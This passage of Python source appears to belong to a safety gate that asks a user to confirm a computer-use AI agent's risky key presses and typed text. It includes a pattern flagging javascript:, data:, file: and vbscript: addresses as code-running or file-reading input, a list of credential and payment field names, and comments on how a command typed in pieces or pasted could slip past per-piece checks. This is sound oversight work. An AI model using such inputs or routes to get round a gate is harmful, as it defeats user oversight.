# its own Return (submits_one_line) read it as an address bar: a separate
# Return there still asks, since the text already in the bar is unknown.
SAFARI_BAR_NAME = "smart search field"


# Typed into an address bar, these run code or read local files instead of
# loading a page: one line ending in Return there still asks.
_SCRIPT_SCHEME = re.compile(r"(?i)^\s*(?:javascript|data|file|vbscript)\s*:")
SCRIPT_BAR_REASON = "a javascript:, data:, file: or vbscript: address entered in the browser runs code or reads files"


def chrome_marked(el: dict) -> bool:
    """The address-bar name or identifier on `el` may be trusted (lead ruling
    W1): a Mac element (an AX role) needs the client's chrome marker
    (`chrome_ui`: its parents reach the window with no AXWebArea; a page
    cannot set it); the Windows and Linux clients send no marker, and their
    address bars keep their name rule."""
    role = str(el.get("role") or "")
    return not role.startswith("AX") or el.get("chrome_ui") is True


def _safari_bar(el: dict, need_chrome: bool = False) -> bool:
    """Safari's address bar by the name its focus report gives (SAFARI_BAR_NAME);
    with `need_chrome` (floor profile), also the chrome marker (chrome_marked)."""
    return (
        str(el.get("role") or "") in SINGLE_LINE_ROLES
        and any(n.lower() == SAFARI_BAR_NAME for n in element_names(el))
        and (not need_chrome or chrome_marked(el))
    )


def submits_one_line(text: str) -> bool:
    """One plain line and then a single Return ("example.com\\n"): what a
    search or an address bar takes. Not two lines, not a Tab or another
    control or format character, and not a javascript:, data: or file:
    address (read with format characters removed: "java\\u200bscript:")."""
    for end in ("\r\n", "\n", "\r"):
        if text.endswith(end):
            body = text[: -len(end)]
            break
    else:
        return False
    if not body.strip() or not plain_line(body):
        return False
    return not _SCRIPT_SCHEME.match("".join(ch for ch in body if unicodedata.category(ch) != "Cf"))


def presses_return(cmd: Command, held: Iterable[str] = ()) -> bool:
    """`press` or `hold` of Return, with or without modifiers (Enter is the
    same key: commands.py maps it to return), or of a chord that submits
    like it (RETURN_CHORDS: Control+M, Control+J, Control+O), also with
    Control already held (`held`)."""
    if cmd.verb == "press":
        return return_chord([*cmd.args["keys"], *held])
    return cmd.verb == "hold" and return_chord([str(cmd.args.get("key")), *held])


# Buttons of a new sheet, dialog or window that only back out: a Return there
# pressing one of them cannot send, delete, replace or discard anything.
# ("Don't Save" discards: not here.)
NEW_LAYER_BACKS_OUT = re.compile(r"^(?:cancel|close|back|no|not now)$", re.IGNORECASE)
# A new container's button a Return may press as its default button, by name,
# beyond risky(): it replaces, discards, removes, goes on, agrees, buys,
# publishes, replies, archives, signs in, or joins, starts or runs something
# (a Return in a meeting-name field joins the call).
NEW_LAYER_DEFAULT_NAMES = re.compile(
    r"\b(?:replace|don[’']?t save|discard|overwrite|remove|continue|ok|okay|confirm|accept|allow|install|buy"
    r"|purchase|subscribe|post|publish|share|reply|forward|archive|sign in|log in|join|start|run|quit)\b",
    re.IGNORECASE,
)


def local_focus_kind(app: str | None, focus: dict) -> str:
    """Native macOS fields eligible for a floor recheck. Never an allow by itself."""
    if secure_field(focus) or element_dialog(focus) or focus.get("layer"):
        return ""
    if (app or "").lower() == "com.apple.finder" and focus.get("standard_no_default") is not True:
        return ""
    return {
        ("com.apple.textedit", "AXTextArea"): "document",
        ("com.apple.ical", "AXTextField"): "event",
        ("com.apple.finder", "AXTextField"): "rename",
        ("com.apple.finder", "AXSearchField"): "search",
    }.get(((app or "").lower(), str(focus.get("role") or "")), "")


def _finder_controls(cmd: Command, app: str | None, focus: dict, now: Sequence[dict]) -> set[str]:
    """Finder's window toolbar and search criteria are not dialog defaults.
    Require native focus, navigation arrows and a window free of overlays."""
    kind = local_focus_kind(app, focus)
    if kind not in {"rename", "search"} or element_name(focus):
        return set()
    if not (
        cmd.verb == "press"
        and cmd.args["keys"] == ["return"]
        or cmd.verb == "type"
        and submits_one_line(cmd.args["text"])
    ):
        return set()
    if any(e.get("layer") or element_dialog(e) or secure_field(e) for e in now):
        return set()
    if not any(_nav_forward_only(e, now, app) for e in now):
        return set()
    return {"share", "remove"} if kind == "search" else {"share"}


def return_into_new_layer(
    cmd: Command, before: Sequence[dict], now: Sequence[dict], *, finder_focus: dict | None = None
) -> str:
    """Why a Return asks when the gate judges it on an on-demand focus read
    in a sheet, dialog, window or popover that opened after the frame the
    line was planned on (the brain fetched the screen again after the read:
    `before` is the line's own table, `now` the new one), or "".

    In such a container Return presses its default button, and the table
    does not say which button is default. So it asks when the new table
    shows a push button the line's table did not that a Return may press
    there: one with no name, or one named like a send, delete, payment or
    credential (risky()) or like a default button that commits
    (NEW_LAYER_DEFAULT_NAMES: Replace, Don't Save, Continue, OK, Post...).
    Back-out buttons (Cancel, Close) and other new buttons of a page (Clear
    search, Open sidebar, Dismiss) do not. Plain spaces are not covered:
    they type into the focused field."""
    if not (presses_return(cmd) or (cmd.verb in TEXT_VERBS and has_line_break(cmd.args["text"]))):
        return ""
    controls = _finder_controls(cmd, "com.apple.finder", finder_focus, now) if finder_focus else set()
    seen = {(e.get("role"), element_name(e)) for e in before if isinstance(e, dict)}
    for el in now:
        if not isinstance(el, dict) or str(el.get("role") or "").strip().lower() not in BUTTON_ROLES:
            continue
        name = element_name(el)
        if (el.get("role"), name) in seen or NEW_LAYER_BACKS_OUT.match(name) or el.get("enabled") is False:
            continue  # seen before, backs out, or disabled (a Return cannot press it)
        if (
            el.get("role") == "AXButton"
            and name.lower() in controls
            and all(n.lower() == name.lower() or not risky(n) for n in element_names(el))
        ):
            continue
        if controls and _nav_forward_only(el, now, "com.apple.finder"):
            continue
        if name and not risky(name) and not NEW_LAYER_DEFAULT_NAMES.search(name):
            continue
        return (
            "always asks: Return in a sheet, dialog or window that opened after the screen this line was "
            f"planned on, where it may press {element_describe(el)}"
        )
    return ""


def search_or_address_field(el: dict, need_chrome: bool = False) -> bool:
    """A real search field (AXSearchField: the Mac client reports a text
    field with that subrole under this role) or a browser's address bar
    (ADDRESS_BAR_IDS, ADDRESS_BAR_NAMES): its Return searches or loads, it
    does not send. A field merely named like one ("Email address", "Search
    notes") is a form field and asks. With `need_chrome` (the floor profile,
    lead ruling W1), an address bar on macOS counts only with the client's
    chrome marker (chrome_marked): a page field can carry the same name."""
    role = str(el.get("role") or "")
    if role == "AXSearchField":
        return True
    if role not in SINGLE_LINE_ROLES or (need_chrome and not chrome_marked(el)):
        return False
    ident = el.get("id")
    if isinstance(ident, str) and ident.strip().lower() in ADDRESS_BAR_IDS:
        return True
    return any(n.lower() in ADDRESS_BAR_NAMES for n in element_names(el))


def browser_address_bar(el: object, marked: bool = True) -> bool:
    """`el` is a browser's own address bar by its browser-chrome
    accessibility: a single-line field with an address-bar identifier
    (ADDRESS_BAR_IDS) or name (ADDRESS_BAR_NAMES, Safari's SAFARI_BAR_NAME).
    A page's search or form field is not: on macOS the client's chrome
    marker is required (chrome_marked, lead ruling W1)."""
    if not isinstance(el, dict) or str(el.get("role") or "") not in SINGLE_LINE_ROLES:
        return False
    if marked and not chrome_marked(el):
        return False
    ident = el.get("id")
    if isinstance(ident, str) and ident.strip().lower() in ADDRESS_BAR_IDS:
        return True
    return any(n.lower() in ADDRESS_BAR_NAMES or n.lower() == SAFARI_BAR_NAME for n in element_names(el))


# A button whose name sends (Send, Submit, Post, Reply, in the languages the
# brain's send check reads): with one on the screen, a Return never runs as
# address-bar navigation under the floor profile (_send_screen).
_SEND_BUTTON = re.compile(r"\b(?:send|submit|post|reply|envoyer|enviar|senden|invia)\b", re.IGNORECASE)


# A file Save panel's own label (macOS): "Save As:" next to the name field.
_SAVE_PANEL = re.compile(r"\bsave as:", re.IGNORECASE)
# Its "Save" commit button.
_SAVE_BUTTON = re.compile(r"^\s*save\s*$", re.IGNORECASE)
# Its "File Format:" pop-up names a file type, not a disk format.
_FILE_FORMAT = re.compile(r"\bfile format\b", re.IGNORECASE)
# A sheet that shares or sends what it saves keeps asking.
_SHARE_WORDS = re.compile(
    r"\b(?:share|shared|sharing|send|upload|publish|post|airdrop|e-?mail|mail|message|invite)\b", re.IGNORECASE
)


def _save_panel_dialog(el: dict, app: str | None = None, screen: Sequence[dict] = ()) -> bool:
    """`el` sits inside a macOS file Save panel sheet whose text has "Save As:",
    is not risky once "File Format:" is set aside, and has no share/send words."""
    if any(risky(n) for n in element_names(el)):
        return False
    if (app or "").strip() and _browser_id(app):
        return False
    dialog = element_dialog(el)
    if not dialog or not _SAVE_PANEL.search(dialog) or _SHARE_WORDS.search(dialog):
        return False
    if el.get("layer") != "sheet" and not any(
        isinstance(e, dict) and e.get("layer") == "sheet" and _SAVE_PANEL.search(element_dialog(e)) for e in screen
    ):
        return False
    return not risky(_FILE_FORMAT.sub(" ", dialog))


def save_panel_field(el: dict, app: str | None = None, screen: Sequence[dict] = ()) -> bool:
    """`el` is the name field of a macOS file Save panel, where typing a
    name and Return save a local file and send nothing: a single-line text
    field whose own names are not risky, in a dialog whose text has the
    panel's "Save As:" label, is not risky once its "File Format:" label is
    set aside, and has no share, send, upload, publish, post, AirDrop, mail
    or message word. The dialog must be a sheet (AXSheet: the field's own
    table layer, or for a focus report, which names no layer, an open sheet
    in the turn's table that shows the panel's "Save As:" label), and the
    app must not be a browser, where a page can draw a dialog labelled the
    same (lead ruling W4)."""
    return str(el.get("role") or "") in SINGLE_LINE_ROLES and _save_panel_dialog(el, app, screen)


def save_panel_save_button(el: dict, app: str | None = None, screen: Sequence[dict] = ()) -> bool:
    """`el` is the Save button of a macOS file Save panel (`AXSheet` with
    "Save As:"), where pressing Save writes a local file and sends nothing
    even though the sheet's "File Format:" label contains the word format."""
    return (
        element_role(el) == "button"
        and bool(_SAVE_BUTTON.fullmatch(element_name(el)))
        and _save_panel_dialog(el, app, screen)
    )


_SEARCH_BOX_ROLES = frozenset({"AXComboBox", "AXSearchField", "combobox", "search"})
# A search box whose own names also send (lead ruling W3): it is no search box.
_SEARCH_BOX_SENDS = re.compile(r"\b(?:send|sends|message|messages|reply|comment|post)\b", re.IGNORECASE)
# Words of a compose or comment screen, where a field named Search is no
# proof Return only searches (_floor_search_box).
_COMPOSE_WORDS = re.compile(r"\b(?:comment|compose|new message|reply|post|send|tweet)\b", re.IGNORECASE)


def _floor_search_box(el: dict, app: str | None, screen: Sequence[dict]) -> bool:
    """Under the floor profile, `el` is a page's search box, where Return
    searches and sends nothing: a combo box or search field whose name or
    placeholder starts with "Search" ("Search Google Maps", "Search"), on a
    screen with no send button (_send_screen) and no compose or comment
    button, in an app that is not a chat or mail app and on no chat or mail
    site (_WEB_CHAT_MAIL in an element name, a value such as the address
    bar URL, or a window title)."""
    if not isinstance(el, dict) or str(el.get("role") or "") not in _SEARCH_BOX_ROLES:
        return False
    names = element_names(el)
    if not any(n.strip().lower().startswith("search") for n in names):
        return False
    if any(_SEARCH_BOX_SENDS.search(n) for n in names):
        return False  # "Search or send a message": the box also sends
    low = (app or "").strip().lower()
    if low in FLOOR_CHAT_APPS or low in _MAIL_APPS:
        return False
    if _send_screen(screen) is not None:
        return False
    for e in screen:
        if not isinstance(e, dict):
            continue
        if _kind(e) == "press" and any(_COMPOSE_WORDS.search(n) for n in element_names(e)):
            return False
        if any(_WEB_CHAT_MAIL.search(str(e.get(k) or "")) for k in ("title", "value", "window")):
            return False
    return True


_OPT_IN = re.compile(
    r"send me (?:the |your |a |an )?(?:(?:daily|weekly|monthly|email|product|marketing|promotional) )*"
    r"(?:newsletters?|news|updates|offers|notifications|emails|reminders)[.!]?",
    re.I,
)


def action_names(el: dict) -> list[str]:
    """A newsletter preference is a toggle. Keep every other name, including a risky id or help text."""
    names = element_names(el)
    if element_role(el) != "checkbox":
        return names
    return [n for n in names if not _OPT_IN.fullmatch(n)]


def _send_screen(screen: Sequence[dict]) -> dict | None:
    """The first button or link in view whose name sends (_SEND_BUTTON), or
    None. Pay, Delete and Sign in buttons keep their own asks (a Space or
    Return with no named focus while one is on the screen); a page's
    donation banner does not make the address bar's Return ask."""
    for el in screen:
        if not isinstance(el, dict) or el.get("offscreen") or _kind(el) != "press":
            continue
        if any(_SEND_BUTTON.search(n) for n in action_names(el)):
            return el
    return None


# Document and editor apps (macOS bundle ids, lowercase), where Return in a
# multi-line text area or document starts a new line: how people type in
# Notes or an editor. Exact ids, never a prefix: a vendor also ships chat apps.
# Browsers, mail and chat apps are never here; Return in their text areas may
# send. Terminal apps are left out: Return runs the line, and the gate's
# terminal rules see only the part the agent typed. Windows and Linux report
# no app the gate can trust, so nothing there is exempt.
#
# Document apps: any text area or document, unless it or what is around it
# reads like a chat or a terminal.
DOCUMENT_APPS = frozenset(
    {
        "com.apple.notes",
        "com.apple.textedit",
        "com.apple.iwork.pages",
        "com.microsoft.word",
        "md.obsidian",
        "net.shinyfrog.bear",
    }
)
# Code editors also hold AI chat and prompt boxes (Cursor's agent, VS Code's
# chat, Copilot Chat, JetBrains AI) and terminals (sudo, ssh), all text areas
# too. Only the code editor itself, named as one (CODE_EDITOR_AREA), is
# exempt; anything else in these apps asks.
CODE_EDITOR_APPS = frozenset(
    {
        "com.apple.dt.xcode",
        "com.microsoft.vscode",
        "com.todesktop.230313mzl4w4u92",  # Cursor
        "com.jetbrains.intellij",
        "com.jetbrains.intellij.ce",
        "com.jetbrains.pycharm",
        "com.jetbrains.pycharm.ce",
        "com.jetbrains.webstorm",
        "com.jetbrains.goland",
        "com.jetbrains.clion",
        "com.jetbrains.rider",
        "com.jetbrains.rubymine",
        "com.jetbrains.phpstorm",
        "com.jetbrains.datagrip",
        "com.jetbrains.rustrover",
        "com.sublimetext.3",
        "com.sublimetext.4",
    }
)
EDITOR_APPS = DOCUMENT_APPS | CODE_EDITOR_APPS
MULTILINE_ROLES = {"AXTextArea", "document"}
MULTILINE_REASON = "multiline text presses Return"
# How a code editor's own text area names itself: Xcode's "Source Editor",
# VS Code's and Cursor's "Editor content; ...", JetBrains' "Editor for
# <file>". At the start of its name; anything else is unsure, and asks.
CODE_EDITOR_AREA = re.compile(r"(?i)^(source editor|editor content|editor for)\b")
# A chat or prompt box (an AI chat panel, a comment thread): Return sends.
CHAT_LIKE = re.compile(
    r"(?i)\b(chat|message|reply|comment|ask|prompt|agent|composer|copilot|assistant|send|question|post|write|input)"
)
# A terminal view (an editor's built-in terminal, a debug console): Return
# runs the line, as in Terminal.app.
TERMINAL_LIKE = re.compile(r"(?i)\b(terminal|console|shell|bash|zsh|fish|powershell|pwsh|cmd|ssh|tty)\b")
# Terminal apps (macOS bundle ids, lowercase): any text area or document in
# one is the terminal.
TERMINAL_APPS = frozenset(
    {
        "com.apple.terminal",
        "com.googlecode.iterm2",
        "dev.warp.warp-stable",
        "net.kovidgoyal.kitty",
        "org.alacritty",
        "io.alacritty",
        "com.github.wez.wezterm",
        "co.zeit.hyper",
        "com.mitchellh.ghostty",
    }
)
# Front apps where a Return with unknown focus may run a shell line (macOS
# bundle ids, lowercase, matched whole after case folding, never as a
# substring): there it asks whatever the confirmations setting
# (SafetyGate._submits_unseen). The terminal apps above, editors and IDEs with
# a built-in terminal, and remote desktop, screen sharing and virtual machine
# apps, where a Return can run a remote or guest shell. With any other known
# front app an unknown-focus Return follows the confirmations switch, as on
# main; with no front app known it asks.
SHELL_LINE_APPS = TERMINAL_APPS | frozenset(
    {
        # Editors and IDEs with a built-in terminal.
        "com.microsoft.vscode",
        "com.microsoft.vscodeinsiders",
        "com.vscodium",
        "com.todesktop.230313mzl4w4u92",  # Cursor
        "com.exafunction.windsurf",
        "dev.zed.zed",
        "com.panic.nova",
        "com.jetbrains.intellij",
        "com.jetbrains.intellij.ce",
        "com.jetbrains.pycharm",
        "com.jetbrains.pycharm.ce",
        "com.jetbrains.webstorm",
        "com.jetbrains.goland",
        "com.jetbrains.clion",
        "com.jetbrains.rider",
        "com.jetbrains.phpstorm",
        "com.jetbrains.rubymine",
        "com.jetbrains.datagrip",
        "com.google.android.studio",
        "org.gnu.emacs",
        "org.vim.macvim",
        # Remote desktop, screen sharing and virtual machines.
        "com.apple.screensharing",
        "com.microsoft.rdc.macos",
        "com.microsoft.rdc.mac",
        "com.realvnc.vncviewer",
        "com.teamviewer.teamviewer",
        "com.philandro.anydesk",
        "com.p5sys.jump.mac.viewer",
        "tv.parsec.www",
        "com.parallels.desktop.console",
        "com.vmware.fusion",
        "com.utmapp.utm",
    }
)


def may_run_shell_line(app: str | None) -> bool:
    """A Return with unknown focus may run a shell line in the front app
    `app` (a bundle id): none is known, or it is one of SHELL_LINE_APPS."""
    return not app or app.casefold() in SHELL_LINE_APPS


def terminal_view(el: object, app: str | None = None) -> bool:
    """A terminal: the role says so (TERMINAL_ROLES), or a text input in a
    terminal app (`app`, the bundle id), or one that, or whose surroundings,
    read like a terminal (TERMINAL_LIKE: a Terminal text area, an editor's
    terminal panel, a PowerShell window)."""
    if not isinstance(el, dict):
        return False
    role = str(el.get("role") or "")
    if role in TERMINAL_ROLES:
        return True
    if role not in TEXT_INPUT_ROLES and role not in MULTILINE_ROLES:
        return False
    if (app or "").lower() in TERMINAL_APPS:
        return True
    return any(TERMINAL_LIKE.search(n.replace("_", " ")) for n in element_surroundings(el))


# Roles where Return picks or presses what is selected and runs no line: a
# list, table, tree or menu and their rows, a button, a tab. Lowercase,
# without macOS's AX.
NO_LINE_ROLES = frozenset(
    {
        "list", "outline", "table", "tree", "browser", "row", "outlinerow", "cell", "listitem", "list item",
        "treeitem", "tree item", "menu", "menubar", "menubaritem", "menuitem", "menu item", "button",
        "push button", "pushbutton", "checkbox", "check box", "radiobutton", "radio button", "popupbutton",
        "tab", "tabgroup", "page tab", "page tab list", "link",
    }
)  # fmt: skip


def runs_line(el: object, app: str | None = None) -> bool:
    """Whether Return at the element may run a line the gate did not see
    typed: anything but a NO_LINE_ROLES element or a single-line field
    (SINGLE_LINE_ROLES, where Return searches or opens an address) that is
    not a terminal's (terminal_view). An element without a role counts."""
    if not isinstance(el, dict):
        return True
    if terminal_view(el, app):
        return True
    if str(el.get("role") or "") in SINGLE_LINE_ROLES:
        return False
    role = str(el.get("role") or "").lower().replace("_", " ")
    return (role[2:] if role.startswith("ax") else role) not in NO_LINE_ROLES


def element_surroundings(el: dict) -> list[str]:
    """Its names and what is around it: the nearest named ancestor, the
    dialog, layer or (client focus) context it sits in."""
    out = element_names(el)
    for k in ("ancestor", "dialog", "layer", "context"):
        v = el.get(k)
        if isinstance(v, str) and v.strip():
            out.append(v.strip())
    return out


def editor_text_area(el: dict, app: str | None) -> bool:
    """A multi-line text area or document where Return starts a new line:
    in a document app (`app` is its bundle id), any one; in a code editor,
    only the editor itself, named as one. Never one that, or whose
    surroundings, read like a chat, a prompt or a terminal."""
    app = (app or "").lower()
    if app not in EDITOR_APPS or str(el.get("role") or "") not in MULTILINE_ROLES:
        return False
    around = [n.replace("_", " ") for n in element_surroundings(el)]  # "terminal_output" is a terminal
    if any(CHAT_LIKE.search(n) or TERMINAL_LIKE.search(n) for n in around):
        return False
    if app in CODE_EDITOR_APPS:
        return any(CODE_EDITOR_AREA.search(n) for n in element_names(el))
    return True


def return_may_send(el: object, app: str | None = None, need_chrome: bool = False) -> bool:
    """A text input whose Return can send or submit: every text input but a
    single-line search or address field (`need_chrome`: see
    search_or_address_field) and, with `app` (the bundle id of the app it is
    in), a text area or document in an editor app."""
    if not isinstance(el, dict):
        return False
    if str(el.get("role") or "") not in TEXT_INPUT_ROLES or search_or_address_field(el, need_chrome):
        return False
    return not editor_text_area(el, app)


def is_focus_key(cmd: Command) -> bool:
    """`press` or `hold` of Space or Return, or a press of a chord that
    submits like Return (RETURN_CHORDS): it presses whatever has focus."""
    if cmd.verb == "press":
        return bool(set(cmd.args["keys"]) & FOCUS_KEYS) or return_chord(cmd.args["keys"])
    return cmd.verb == "hold" and cmd.args.get("key") in FOCUS_KEYS


MODIFIER_KEYS = {"cmd", "control", "option", "shift", "fn"}
CHORD_MODIFIERS = {"cmd", "control", "option"}


def has_line_break(text: str) -> bool:
    return any(ch in LINE_BREAKS for ch in text)


def fires_at_point(cmd: Command) -> bool:
    """A pixel click or double click, a drag (it lands on the drop), or a
    mouse release (a button fires where it is let go): the line acts on
    whatever is at a point."""
    if cmd.verb in ("click", "double"):
        return "x" in cmd.args
    return cmd.verb == "drag" or (cmd.verb == "release" and cmd.args.get("key") == "mouse")


def pastes(keys: set[str]) -> bool:
    """A key line that pastes the clipboard into what has focus: Cmd+V or
    Control+V, Paste and Match Style included."""
    keys = {_unside(k) for k in keys}
    return "v" in keys and bool(keys & {"cmd", "control"})


# A target the brain took from the client's fresh focus report (client.state
# ax_focus), not from its own plan: what keys reach now, whatever the line names.
REPORTED_FOCUS = "reported_focus"
# Push buttons on every client: Space and Return press them.
BUTTON_ROLES = frozenset({"axbutton", "button", "push button", "pushbutton", "push_button"})


def focused_button(els: Sequence[dict]) -> str:
    """Why a Space, Return or typed space asks when the client reports a
    button has focus, or "": an older client types through keys into
    whatever has focus, so a dialog's default button takes the space.
    Worded so the confirmation names it (dispatch.ask)."""
    for el in els:
        if isinstance(el, dict) and str(el.get("role") or "").strip().lower() in BUTTON_ROLES:
            return f"the focused element is {element_describe(el)}, where a space or Return presses it"
    return ""


def presses_focus(cmd: Command) -> bool:
    """Space or Return reaching whatever has focus: `press`/`hold` of the
    key, or typed text with a space or a line break in it."""
    if is_focus_key(cmd):
        return True
    return cmd.verb in TEXT_VERBS and (" " in cmd.args["text"] or has_line_break(cmd.args["text"]))


def leaves_field_at(text: str) -> int:
    """Where typed text can first move focus out of the field, or -1: Tab,
    backtab (U+0019), Escape and every other control character but a line
    break (a line break presses the focused element; it is checked apart)."""
    for i, ch in enumerate(text):
        if ch not in LINE_BREAKS and unicodedata.category(ch) == "Cc":
            return i
    return -1


def _tab_then_press(text: str) -> bool:
    i = leaves_field_at(text)
    return i >= 0 and (" " in text[i:] or has_line_break(text[i:]))


# The line typed since the last Return. A command typed in pieces (`type
# "freefall run "`, `type "--live --yes-live"`, `press return`) passes each
# piece's check, so the Return that runs it checks the whole line again against
# the deny and agent rules. One record per session (TypedLine), so it spans
# the session's tasks and direct commands, clicks and focus changes (the gate
# cannot see what a click did to it); any Return ends it, also one in another
# field. A lone Delete drops its last character. Not seen: other erase and
# reorder keys, shell continuation lines, history recall, pasted text
# (docs/safety.md). A line longer than the cap keeps its tail and its Return
# asks.
TYPED_LINE_CAP = 4000
TYPED_LINE_NOTE = " (the whole typed line)"


@dataclass
class TypedLine:
    """Text typed since the last Return. Shared by reference: the server's
    gates all hold their session's one, like its held keys."""

    text: str = ""
    overflow: bool = False
    # A key changed the line where the gate cannot follow (UNSEEN_KEY_CHORDS:
    # history recall, a paste, a cursor move): `text` is not what Return runs.
    unknown: bool = False


# Keys after which the line typed so far is not what Return will run: a
# history recall (Up, Down, Control+P, Control+N, a Control+R search), a
# paste (Cmd+V, Control+V, Control+Shift+V, Control+Y's yank),
# and a cursor move, after which typed text lands mid-line (Left, Right,
# Home, End, Control+A, E, B or F, Option or Cmd with an arrow, Option+B or F).
UNSEEN_KEYS = frozenset({"up", "down", "left", "right", "home", "end"})
UNSEEN_KEY_CHORDS = [
    *({"control", k} for k in ("p", "n", "r", "a", "e", "b", "f", "y", "v")),
    {"cmd", "v"},
    {"option", "b"},
    {"option", "f"},
]


def leaves_line_unseen(keys: Iterable[str]) -> bool:
    """Keys down together that recall, paste or move the caret in a line
    (UNSEEN_KEYS, UNSEEN_KEY_CHORDS), with sides folded."""
    down = {_unside(k) for k in keys}
    return bool(down & UNSEEN_KEYS) or any(c <= down for c in UNSEEN_KEY_CHORDS)


UNSEEN_LINE_REASON = "the line was recalled, pasted or edited with keys the gate cannot follow"


def line_after(text: str) -> str | None:
    """The text after its last line break that ends a line, or None when no
    line ends in it. A backslash before the break continues the line."""
    for i in range(len(text) - 1, -1, -1):
        if text[i] in LINE_BREAKS and not (i > 0 and text[i - 1] == "\\"):
            return text[i + 1 :]
    return None


def _unside(k: str) -> str:
    """rightcmd -> cmd (a right-hand modifier counts as the modifier)."""
    return k.removeprefix("right") if k.startswith("right") and k != "right" else k


def typed_key(ch: str) -> str:
    """The key a typed character goes down as, for chords under held keys."""
    if ch in LINE_BREAKS:
        return "return"
    return {" ": "space", "\t": "tab"}.get(ch, ch.lower())


# Navigation / clipboard / view combos that cannot send, delete or buy anything.
SAFE_COMBOS = [
    {"cmd", "l"},
    {"cmd", "t"},
    {"cmd", "f"},
    {"cmd", "c"},
    {"cmd", "a"},
    {"cmd", "z"},
    {"cmd", "space"},
    {"cmd", "tab"},
    {"cmd", "shift", "t"},
    {"cmd", "r"},
    {"cmd", "["},
    {"cmd", "]"},
    {"cmd", "="},
    {"cmd", "+"},
    {"cmd", "-"},
    {"shift", "tab"},
    {"cmd", "shift", "tab"},
    {"control", "tab"},
    {"control", "shift", "tab"},
]
# Windows and Linux use these (the session's platform; ctrl is "control",
# alt "option", the Windows or Super key "cmd" after normalize_key).
WINDOWS_SAFE_COMBOS = [{"control", key} for key in ("l", "t", "f", "c", "a", "z", "r", "tab", "=", "+", "-")] + [
    {"shift", "tab"},
    {"option", "tab"},
    {"control", "shift", "tab"},
    {"control", "shift", "t"},
]
CHECK_VERBS = {"click", "double", "drag", "type", "press", "el_press", "el_type", "open", "menu"}
# Element commands are gated like the pixel commands they replace: `press #N`
# like a click (always risk-checked, with the element's role and name in the
# question), `type #N "..."` like type (deny rules too). `focus #N` only moves
# keyboard focus inside the target app, like a move: no risk check.
TEXT_VERBS = {"type", "el_type"}

# Fast path (first tier). Pressing an ordinary text field by its element id
# only moves focus, and one line typed into it by id cannot send, delete or
# pay: Return, a send shortcut or a button press does that, and those are
# checked on their own. Element commands only: the client re-reads the
# element before acting, while a pixel click can land on an unnamed button
# inside a field, a truncated table can mislead the hit test, and a page can
# fake a text role. AXTextArea is left out (documents, terminals, code
# editors), and so is AXComboBox (a select-style combo box picks an option,
# such as Delete, from one typed letter).
FAST_INPUT_ROLES = {"AXTextField", "AXSearchField"}
FAST_VERBS = {"el_press", "el_type"}
# Exact roles and names, never a guess from an absence of risk words.
_PANES = frozenset(
    {
        "general",
        "appearance",
        "accessibility",
        "bluetooth",
        "displays",
        "keyboard",
        "mouse",
        "notifications",
        "sound",
        "trackpad",
        "wallpaper",
        "wi-fi",
        "network",
        "desktop & dock",
        "battery",
        "control center",
    }
)
_NAV_BUTTONS = {"back", "go back", "forward", "go forward", "show sidebar", "hide sidebar"}
_NAV_CONTEXT = re.compile(
    r"auth|allow|permission|grant|access to|approve|confirm|log[ -]?(in|out)|sign[ -]?(in|out)|"
    r"quit|close|unsaved|discard|erase|restart|shut[ -]?down|sleep|lock|reset|install|"
    r"send|submit|delete|pay|buy|purchase|remove|trash|password|credential|transfer|checkout|order"
)


def _navigation(el: dict, app: str | None, context: str, screen: Sequence[dict]) -> bool:
    """A native navigation press. Unknown apps, secondary names, dialogs,
    web controls and uncertain context stay on the scored path."""
    if not app or el.get("enabled") is False or el.get("suggestion") or el.get("subrole"):
        return False
    role, name = el.get("role"), element_name(el).lower()
    browser = floor_bar_browser(app)
    settings = app.lower() == "com.apple.systempreferences"
    finder = app.lower() == "com.apple.finder"
    if not (settings or finder or browser):
        return False
    names: set[str] | frozenset[str]
    if role in FAST_INPUT_ROLES:
        if not (browser and browser_address_bar(el, marked=False)):
            return False
        names = ADDRESS_BAR_NAMES | ADDRESS_BAR_IDS | {SAFARI_BAR_NAME}
    elif role in {"AXButton", "AXMenuItem"}:
        names = _NAV_BUTTONS
    elif settings and role in {"AXTab", "AXRow"}:
        names = _PANES
    elif finder and role == "AXRow" and el.get("ancestor", "").lower() == "sidebar":
        names = {"downloads", "documents", "desktop", "applications", "recents"}
    elif finder and role == "AXTab":
        names = {"general", "tags", "sidebar", "advanced"}
    else:
        return False
    if name not in names or not (el.get("title") or el.get("label") or el.get("placeholder")):
        return False
    if el.get("layer") not in (None, "menu") or element_dialog(el):
        return False
    if any(n.lower() not in names for n in element_names(el)):
        return False
    if el.get("ancestor", "").lower() not in {"", "sidebar", "toolbar", "view", "go"}:
        return False
    if el.get("value", "") not in ("", "0", "1", element_name(el)):
        return False
    if unread_words(context) or risky(context) or any(_NAV_CONTEXT.search(r) for r in readings(context)):
        return False
    return not unread_app(screen) and not any(
        element_dialog(e) or e.get("layer") in {"dialog", "sheet", "popover"} for e in screen if isinstance(e, dict)
    )


# A fast line goes to the client with `ax_only`: if the field refuses AX
# focus, the client refuses the line with this error instead of clicking or
# typing at the element's centre, and the brain checks it the normal way.
AX_FOCUS_FAILED = "ax_focus_failed"
# The floor for Space, Return or spaced text when nothing names the focus.
UNKNOWN_FOCUS = "the focused element is unknown"
# A client refuses to type into a password field unless the line carries
# `confirmed` (the user said yes to it); the brain then asks and sends it
# again with the yes.
SECURE_FIELD = "secure_field"
# Names of fields that take credentials, payment, identity or recovery
# details. Matched as substrings of every `readings()` copy of every name
# (normalized, casefolded, marks stripped, lookalike letters as Latin), so a
# compound like Kartennummer or Bestätigungscode matches its stem. Broad on
# purpose: a false match only costs one decider call.
_SENSITIVE_LATIN = (
    # password, user name, sign-in, email, account
    "pass|pwd|kennw|wachtw|hasł|hasl|contrase|senha|mot de passe|mdp|parola|"
    "user|benutzer|utilisateur|usuari|utilizador|utente|gebruiker|użytkown|uzytkown|nutzer|"
    "login|log in|logon|sign in|signin|anmeld|einlogg|identifiant|connexion|inloggen|accedi|"
    "mail|courriel|correo|account|konto|compte|cuenta|conta|conto|rekening|"
    # card, card security code, bank
    "card|karte|karten|carte|tarjeta|cartão|cartao|carta|kaart|karta|karty|"
    "cvv|cvc|csc|cvn|cid|cryptogramme|prüfziffer|pruefziffer|iban|swift|routing|sort code|bank|"
    # codes: OTP, verification, security
    "code|codice|código|codigo|kod|otp|one-time|one time|einmal|"
    "verif|bestätig|bestatig|vérif|weryfik|controll|"
    "secur|sécur|segur|sicher|sicur|beveilig|bezpiecz|"
    "token|secret|geheim|segredo|secreto|private|privat|privé|privad|"
    # crypto wallet recovery
